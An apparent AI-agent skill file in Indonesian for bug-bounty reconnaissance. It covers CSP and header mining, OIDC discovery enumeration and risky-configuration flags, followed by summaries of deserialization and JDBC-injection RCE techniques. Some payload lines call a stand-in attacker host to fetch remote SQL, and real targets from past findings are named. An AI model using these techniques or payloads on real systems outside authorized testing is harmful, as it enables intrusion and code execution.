---
name: auth-surface-enum
description: GUNAKAN SKILL INI selama recon (Fase 6) pada setiap target. Menambang header respons HTTP (CSP / CORS / X-* / Set-Cookie) dan endpoint OIDC discovery untuk memetakan seluruh infrastruktur auth + layanan tanpa crawl. Otomatis menandai grant OIDC berbahaya (password / ROPC / implicit / kustom), scope berdampak tinggi (admin / *_all_*), PKCE hilang, metode auth token-endpoint yang longgar, dan host microservice/S3-bucket yang bocor via CSP.
---

# Enumerasi Auth Surface & Service Map

## Kapan Menjalankan
Jalankan selama `/recon` sebagai **Fase 6** (setelah recon historis + JS, sebelum pengujian). Jalankan ulang kapan pun Anda menemukan subdomain auth baru. Kepadatan wawasan dari satu sumber mengalahkan sebagian besar fase recon lain — pada Nedap Healthcare (2026-05) satu header CSP memunculkan 12 bucket S3 + 4 microservice + penyedia IAM; satu OIDC discovery pada SDB Identity memunculkan grant `password` + ROPC kustom dan scope `ecd_all_clients`.

## Mengapa
- Service-graph dari CSP tidak memerlukan autentikasi, tidak memerlukan crawl, dan jarang dibersihkan.
- OIDC discovery sengaja bersifat publik — tetapi implikasi operasionalnya (grant mana yang diaktifkan, scope mana yang ada) rutin terlewat oleh triager dan kadang oleh pemilik program.

---

## Fase A — Penambangan Header / CSP

### Langkah A1 — Tarik setiap header respons yang dapat dijangkau untuk host in-scope
```bash
mkdir -p cache/headers
HOSTS="kamino.ons.io app.target.com api.target.com login.target.com"   # in-scope only
for h in $HOSTS; do
  curl -skI "https://$h/" --max-time 6 > "cache/headers/$h.txt" 2>/dev/null
  done
  ```
  
  ### Langkah A2 — Tarik *satu body penuh* per host juga — CSP sering hanya menempel pada respons body, bukan HEAD
  ```bash
  for h in $HOSTS; do
    curl -sk "https://$h/" --max-time 8 -D "cache/headers/$h-body-headers.txt" -o /dev/null
    done
    ```
    
    ### Langkah A3 — Ekstrak host yang direferensikan di CSP / CORS / Set-Cookie
    ```bash
    # CSP hosts (connect-src, img-src, script-src, frame-src, etc.)
    grep -hoiE 'content-security-policy[^:]*:\s*[^\r\n]+' cache/headers/*.txt \
    | grep -oE 'https?://[a-zA-Z0-9.*-]+|wss?://[a-zA-Z0-9.*-]+|\*\.[a-zA-Z0-9.-]+' \
    | sort -u > cache/headers/csp-hosts.txt
    wc -l cache/headers/csp-hosts.txt
    
    # S3 buckets (very common in CSP img-src on healthcare/ecommerce)
    grep -oE '[a-zA-Z0-9-]+\.s3[a-z0-9.-]*\.amazonaws\.com' cache/headers/*.txt | sort -u > cache/headers/s3-buckets.txt
    
    # CloudFront distributions
    grep -oE 'd[a-z0-9]{12,14}\.cloudfront\.net' cache/headers/*.txt | sort -u > cache/headers/cloudfront.txt
    
    # CORS — flag dangerous combos
    grep -hiE 'access-control-allow-(origin|credentials)' cache/headers/*.txt
    ```
    
    ### Langkah A4 — Otomatis tandai pola header berisiko
    | Pola | Mengapa penting |
    |---------|----------------|
    | `Access-Control-Allow-Origin: <reflected-origin>` + `Access-Control-Allow-Credentials: true` | Per aturan tidak dapat ditawar CLAUDE.md: **eskalasi CORS hanya pada kombinasi ini + data sensitif**. Keduanya harus ada. |
    | `WWW-Authenticate: Basic realm="..."` pada path aplikasi | Biasanya dekoratif — konfirmasi dengan probe 10 path acak; jika semua mengembalikan 302/404 alih-alih 401, gerbangnya **hanya di `/`** (pola Nedap kamino.ons.io). |
    | `WWW-Authenticate: Query realm="..."` (non-standar) | Auth query-param kustom — fuzz nama param (`token`, `access_token`, `key`, `auth`, dll.); nilai yang salah-tetapi-tidak-kosong sering memicu 500 (pola Nedap `/ons_berichten?token=*`). |
    | `Set-Cookie: <name>=<base64>` tanpa path/scope lain | State terenkripsi di cookie — melacak parameter pra-auth `?jump=` / `returnUrl=`; kandidat open-redirect pasca-auth. |
    | `X-Powered-By: ASP.NET / Express / PHP/X.Y.Z` | Pengungkapan versi — suapkan ke pencarian CVE. |
    | `Server: nginx <version>`, `Apache/<version>` | Sama. |
    | `Request-Context: appId=cid-v1:<uuid>` | ID instance Azure App Insights — mengonfirmasi hosting Azure + membocorkan pengenal app. |
    
    ---
    
    ## Fase B — Enumerasi OIDC Discovery
    
    ### Langkah B1 — Untuk setiap subdomain `auth.*` / `login.*` / `iam.*` / `id.*` / `sso.*` / `accounts.*`:
    ```bash
    mkdir -p cache/oidc
    AUTH_HOSTS="login.target.com sso.target.com id.target.com web.ons-iam.nl sdbidentity.nl"
    for h in $AUTH_HOSTS; do
      for path in /.well-known/openid-configuration /.well-known/oauth-authorization-server /openid/config /oidc/.well-known/openid-configuration; do
        URL="https://$h$path"
        CODE=$(curl -sk -o "cache/oidc/$h-$(echo $path | tr / _).json" -w '%{http_code}' "$URL" --max-time 6)
        if [ "$CODE" = "200" ]; then
          echo "OIDC: $URL ($CODE)"
          fi
          done
          done
          ```
          
          ### Langkah B2 — Untuk setiap discovery yang berhasil, ekstrak & analisis
          ```bash
          # Pretty-print key fields
          for f in cache/oidc/*.json; do
            echo "=== $f ==="
            py -c "
            import json
            d = json.load(open(r'$f'))
            print('issuer:', d.get('issuer'))
            print('grants:', d.get('grant_types_supported'))
            print('scopes:', d.get('scopes_supported'))
            print('auth methods:', d.get('token_endpoint_auth_methods_supported'))
            print('claims:', d.get('claims_supported'))
            print('PKCE:', d.get('code_challenge_methods_supported'))
            print('introspection:', d.get('introspection_endpoint'))
            print('device_authorization:', d.get('device_authorization_endpoint'))
            print('par:', d.get('pushed_authorization_request_endpoint'))
            print('require_par:', d.get('require_pushed_authorization_requests'))
            "
            done
            ```
            
            ### Langkah B3 — Otomatis tandai konfigurasi OIDC berisiko
            
            | Sinyal | Severity | Mengapa |
            |--------|----------|-----|
            | `password` di `grant_types_supported` | 🔴 High | Resource Owner Password [REDACTED] — melewati MFA + federasi, permukaan brute-force di `/connect/token`, sering rate-limit lebih lemah daripada UI |
            | `implicit` di `grant_types_supported` | 🟡 Medium | Deprecated, token-di-URL — masih dapat diterima dicatat, meningkatkan permukaan |
            | `*_grant` kustom (mis. `sdb_api_ropc_grant`, `vendor_extension_grant`) | 🔴 High | Grant kustom sering mengimplementasikan ulang validasi dengan buruk. Uji token endpoint dengan nama param terdokumentasi. |
            | `none` di `token_endpoint_auth_methods_supported` | 🟡 Medium | Klien publik diizinkan — konfirmasi apakah klien alur rahasia dapat dipanggil tanpa secret |
            | `code_challenge_methods_supported` hilang (tanpa PKCE) | 🟡 Medium | Permukaan intersepsi kode OAuth |
            | Nama scope dengan `admin`, `all_clients`, `all_users`, `super`, `internal`, `*_all_*`, `*.admin` | 🔴 High | Scope over-privileged — temukan client_id yang diizinkan memintanya |
            | `device_authorization_endpoint` terekspos | 🟢 Catatan | Permukaan phishing device-code — berguna untuk rantai phishing |
            | `request_parameter_supported: True` dan JWE tidak ditegakkan | 🟡 Medium | JWT request object diterima — kandidat `alg=none` / SSRF via `request_uri` |
            | `userinfo_endpoint` mengembalikan 200 tanpa auth | 🔴 High | Kebocoran PII langsung |
            
            Tulis `cache/oidc/SUMMARY.md` dengan satu baris per IdP yang menunjukkan flag yang diangkat.
            
            ### Langkah B4 — Kewajaran issuer + JWKS
            ```bash
            # Pull JWKS — expect RS256 keys, multiple kid entries
            for f in cache/oidc/*.json; do
              JWKS=$(py -c "import json; print(json.load(open(r'$f')).get('jwks_uri',''))")
              [ -n "$JWKS" ] && curl -sk "$JWKS" -o "cache/oidc/$(basename $f .json)-jwks.json"
              done
              ```
              Tandai:
              - Kunci tunggal dengan `alg: HS256` (simetris — risiko penggunaan ulang / kebocoran secret)
              - Nilai `kid` yang terlihat seperti integer berurutan (rotasi dapat diprediksi)
              - Lebih dari 5 kunci di-cache — potensi penerimaan kunci lama
              
              ---
              
              ## Fase C — Sidik Jari Identity-Server / Zitadel / Auth0 / Cognito Umum
              
              | Sidik jari | Stack | Pengujian pertama |
              |-------------|-------|-----------|
              | `/Account/TenantSelection?returnUrl=` | ASP.NET Core IdentityServer4 / Duende | Uji open redirect `returnUrl`; probe `/grants`, `/diagnostics`, `/Manage` (digerbangi auth) |
              | `/oauth/v2/authorize?...&scope=urn:zitadel:iam:org:domain:primary:...` | Zitadel | Uji registrasi klien publik `/ui/login/register`, perbandingan domain prod-vs-staging |
              | `/authorize?...&audience=...` + `client_id=auth0|...` | Auth0 | Uji grant passwordless/OTP, replay tantangan MFA |
              | `/oauth2/authorize?...&identity_provider=...` | AWS Cognito | Uji enum `username=admin&UserPoolId=...`, GSI dapat diprediksi |
              | `/login.srf` | Microsoft Entra | Kebingungan SSO |
              | `/realms/<name>/protocol/openid-connect/auth` | Keycloak | Uji `prompt=none`, role-mapping, default klien publik |
              
              ---
              
              ## Fase D — Bangun Service-Graph
              
              Setelah A + B + C, tulis `cache/endpoints/<target>-service-map.md` dengan:
              
              ```markdown
              # Service Map — <target>
              Generated: <date>
              
              ## Sources
              - CSP from <host> response → N hosts
              - OIDC discovery on <issuer> → grants/scopes/claims
              - Subdomain CT enum → N
              - Live probe → N
              
              ## Hosts (from CSP connect-src + script-src + frame-src)
              | Host | Source | Status | Notes |
              |------|--------|--------|-------|
              
              ## S3 Buckets
              | Bucket | Region | ListBucket | Notes |
              |--------|--------|------------|-------|
              
              ## OIDC Identity Providers
              | Issuer | Stack | Risky grants | High-impact scopes | Auth methods |
              |--------|-------|--------------|--------------------|--------------|
              
              ## Microservices (per CSP)
              | Domain pattern | Inferred purpose | Status |
              |----------------|------------------|--------|
              ```
              
              ---
              
              ## Fase E — Otomatis tulis Permukaan Teratas ke catatan recon
              
              Tambahkan ke `notes/recon-<date>.md` di bawah "Top 3 Surfaces to Test Next Session":
              - Promosikan **setiap** flag 🔴 High Fase B Langkah B3 ke kandidat permukaan top-3
              - Promosikan pola tenant apa pun (mis. `<tenant>-staging.X`) yang ditemukan via referensi subdomain Fase A
              - Promosikan bucket S3 bocor-via-CSP mana pun dengan ListBucket diizinkan (HEAD `https://<bucket>.s3.amazonaws.com/` → 200/403/404)
              
              ---
              
              ## Output
              
              Satu baris progres per fase:
              ```
              [A] CSP hosts: 12 / S3 buckets: 12 / CORS flags: 0
              [B] OIDC IdPs: 2 / risky grants: password, sdb_api_ropc_grant / high scopes: ecd_all_clients
              [C] Stack: IdentityServer (ASP.NET) + Zitadel
              [D] service-map.md written
              [E] 2 surfaces promoted to top-3
              ```
              
              Cache semuanya. Sesi berikutnya menggunakan ulang ini dengan nol fetch ulang jika `cache/oidc/` dan `cache/headers/` berumur < 7 hari.
              
              ## Teknik Tambahan CTBB
              
              ### Deserialisasi ViewState ASP.NET via Machine Key yang Terungkap
              **Kelas:** Deserialization / RCE  
              **Episode:** Ep. 54  
              **Cara:** ASP.NET menggunakan machineKey (disimpan di web.config atau machine.config) untuk menandatangani dan secara opsional mengenkripsi data ViewState. Jika machineKey terungkap via kerentanan file read (LFI, path traversal, paparan file backup), penyerang dapat menghasilkan blob ViewState berbahaya menggunakan ysoserial.net yang berisi rantai gadget deserialisasi .NET. Mengirimkan parameter `__VIEWSTATE` yang dibuat ini ke halaman ASP.NET mana pun menyebabkan server mendeserialisasi objek berbahaya, mengeksekusi perintah arbitrer dengan hak akses application pool.  
              **Pemicu:** Dapatkan machineKey ASP.NET dari web.config, hasilkan rantai gadget ViewState ysoserial.net, dan kirimkan sebagai parameter `__VIEWSTATE` ke halaman mana pun.
              
              ### Deserialisasi Tidak Aman via Parameter Objek Terserialisasi
              **Kelas:** Deserialization / RCE  
              **Episode:** Ep. 54  
              **Cara:** Aplikasi yang menserialisasi objek untuk penyimpanan atau transmisi (PHP `serialize()`, Java `ObjectInputStream`, Python `pickle`, Ruby `Marshal`, .NET `BinaryFormatter`) dan kemudian mendeserialisasi data yang dikendalikan pengguna tanpa pemeriksaan tipe rentan. Dengan mengganti payload terserialisasi yang dibuat (rantai gadget dari ysoserial untuk Java, PHPGGC untuk PHP) untuk cookie atau parameter terserialisasi yang sah, penyerang menyebabkan proses deserialisasi mengeksekusi kode arbitrer. Identifikasi: cari parameter berenkode base64 dengan magic byte yang dapat dikenali (`rO0` untuk Java, `O:` untuk PHP).  
              **Pemicu:** Identifikasi parameter yang berisi objek terserialisasi berenkode base64 — periksa prefix `rO0` untuk Java, `O:` untuk PHP. Hasilkan rantai gadget dengan ysoserial/PHPGGC dan kirimkan sebagai pengganti.
              
              ### Deserialisasi PHP Plugin WordPress via Rantai POP
              **Kelas:** Deserialization / RCE  
              **Episode:** Ep. 55  
              **Cara:** Injeksi objek PHP (via `unserialize()`) menjadi RCE ketika codebase target berisi rantai POP (Property Oriented Programming): serangkaian pemanggilan magic method PHP (`__wakeup`, `__destruct`, `__toString`, `__call`) yang memicu eksekusi kode arbitrer ketika deserialisasi mengaktifkan objek yang dibuat. PHPGGC menyediakan rantai siap-pakai untuk framework PHP populer (Laravel, Symfony, Yii, plugin WordPress seperti Dompdf).  
              **Pemicu:** Identifikasi pemanggilan `unserialize()` PHP pada data yang dikendalikan pengguna, enumerasi framework/pustaka PHP yang terpasang, pilih rantai gadget PHPGGC yang sesuai, dan kirimkan payload yang dibuat.
              
              ### RCE Channel HTTP .NET Remoting via Deserialisasi
              **Kelas:** Deserialization / RCE  
              **Episode:** Ep. 59  
              **Cara:** Aplikasi .NET legacy yang mengekspos endpoint `.NET Remoting` melalui HTTP (dapat diakses via URL berakhiran `.rem` atau `.soap`) rentan terhadap serangan deserialisasi. Channel HTTP mendeserialisasi payload `BinaryFormatter` atau `SoapFormatter` dari request tanpa autentikasi. Mengirim rantai gadget yang dibuat (mis. TypeConfuseDelegate, WindowsIdentity via ysoserial.net) menyebabkan RCE pada server.  
              **Pemicu:** Identifikasi endpoint HTTP `.rem` atau `.soap` — kirim payload rantai gadget `BinaryFormatter` via POST untuk mencapai RCE melalui deserialisasi .NET Remoting.
              
              ### Kebingungan Tipe Klien HTTP SOAP .NET — Penulisan File Arbitrer / Penangkapan Hash NTLM
              **Kelas:** Deserialization / SSRF / NTLM  
              **Episode:** Ep. 163  
              **Cara:** Dalam kelas `HttpWebClientProtocol` .NET (digunakan untuk SOAP), saat menginisialisasi request web HTTP, kode menggunakan operator `as` C# untuk mentransmisikan URI ke `HttpWebRequest`. Jika URI non-HTTP diberikan (`file://`, `\UNC\share`), operator `as` mengembalikan `null` alih-alih melempar exception, dan kode melanjutkan eksekusi setelah null check. Dengan URI `file://`, body XML SOAP ditulis langsung ke disk — memungkinkan penulisan file arbitrer, berpotensi sebagai webshell `.aspx`. Dengan URI `\UNC\share`, server mencoba mengautentikasi ke share SMB, membocorkan hash NTLM-nya.  
              **Pemicu:** Aplikasi .NET apa pun yang mengekspos endpoint SOAP/WSDL di mana Anda mengendalikan parameter URL target — uji dengan URI `file://` dan UNC path.
              
              ### RCE Pra-Autentikasi Metabase via Injeksi JDBC
              **Kelas:** Pre-Auth RCE / Perangkat Lunak Rentan Diketahui  
              **Episode:** Ep. 30  
              **Cara:** Metabase (platform analitik open-source) memiliki RCE pra-auth di mana endpoint `/api/setup/token` mengekspos token setup bahkan setelah setup awal selesai. Menggunakan token ini, penyerang tanpa autentikasi memanggil `/api/setup/validate` dengan string koneksi JDBC database H2 yang dibuat berisi parameter `INIT` yang mengeksekusi perintah shell arbitrer saat driver JDBC menginisialisasi. Pola: injeksi JDBC menuju RCE pra-auth.  
              **Pemicu:** Ambil token setup dari `/api/setup/token`, lalu POST ke `/api/setup/validate` dengan URL JDBC yang berisi `INIT=RUNSCRIPT FROM 'http://attacker.com/rce.sql'`.
              
              ### Baca/Tulis File Driver JDBC via Parameter URL
              **Kelas:** Pre-Auth RCE / Injection  
              **Episode:** Ep. 31  
              **Cara:** Beberapa driver JDBC mendukung parameter URL yang memungkinkan operasi sistem file berbahaya. Driver JDBC MySQL dengan `allowLoadLocalInfile=true` memungkinkan membaca file lokal arbitrer ketika server mengirim perintah `LOAD DATA LOCAL INFILE`. Driver JDBC H2 mendukung parameter `INIT` yang mengeksekusi skrip SQL saat pembentukan koneksi, termasuk perintah `RUNSCRIPT` yang dapat mengambil dan mengeksekusi SQL remote. Ketika sebagian string koneksi JDBC dikendalikan pengguna (host database, nama, atau parameter tambahan), kemampuan ini dapat dipersenjatai.  
              **Pemicu:** Jika sebagian string koneksi JDBC dapat dikendalikan pengguna — suntikkan `&allowLoadLocalInfile=true` (MySQL) atau `?INIT=RUNSCRIPT FROM 'http://attacker.com/cmd.sql'` (H2) untuk mencapai baca file atau eksekusi kode.
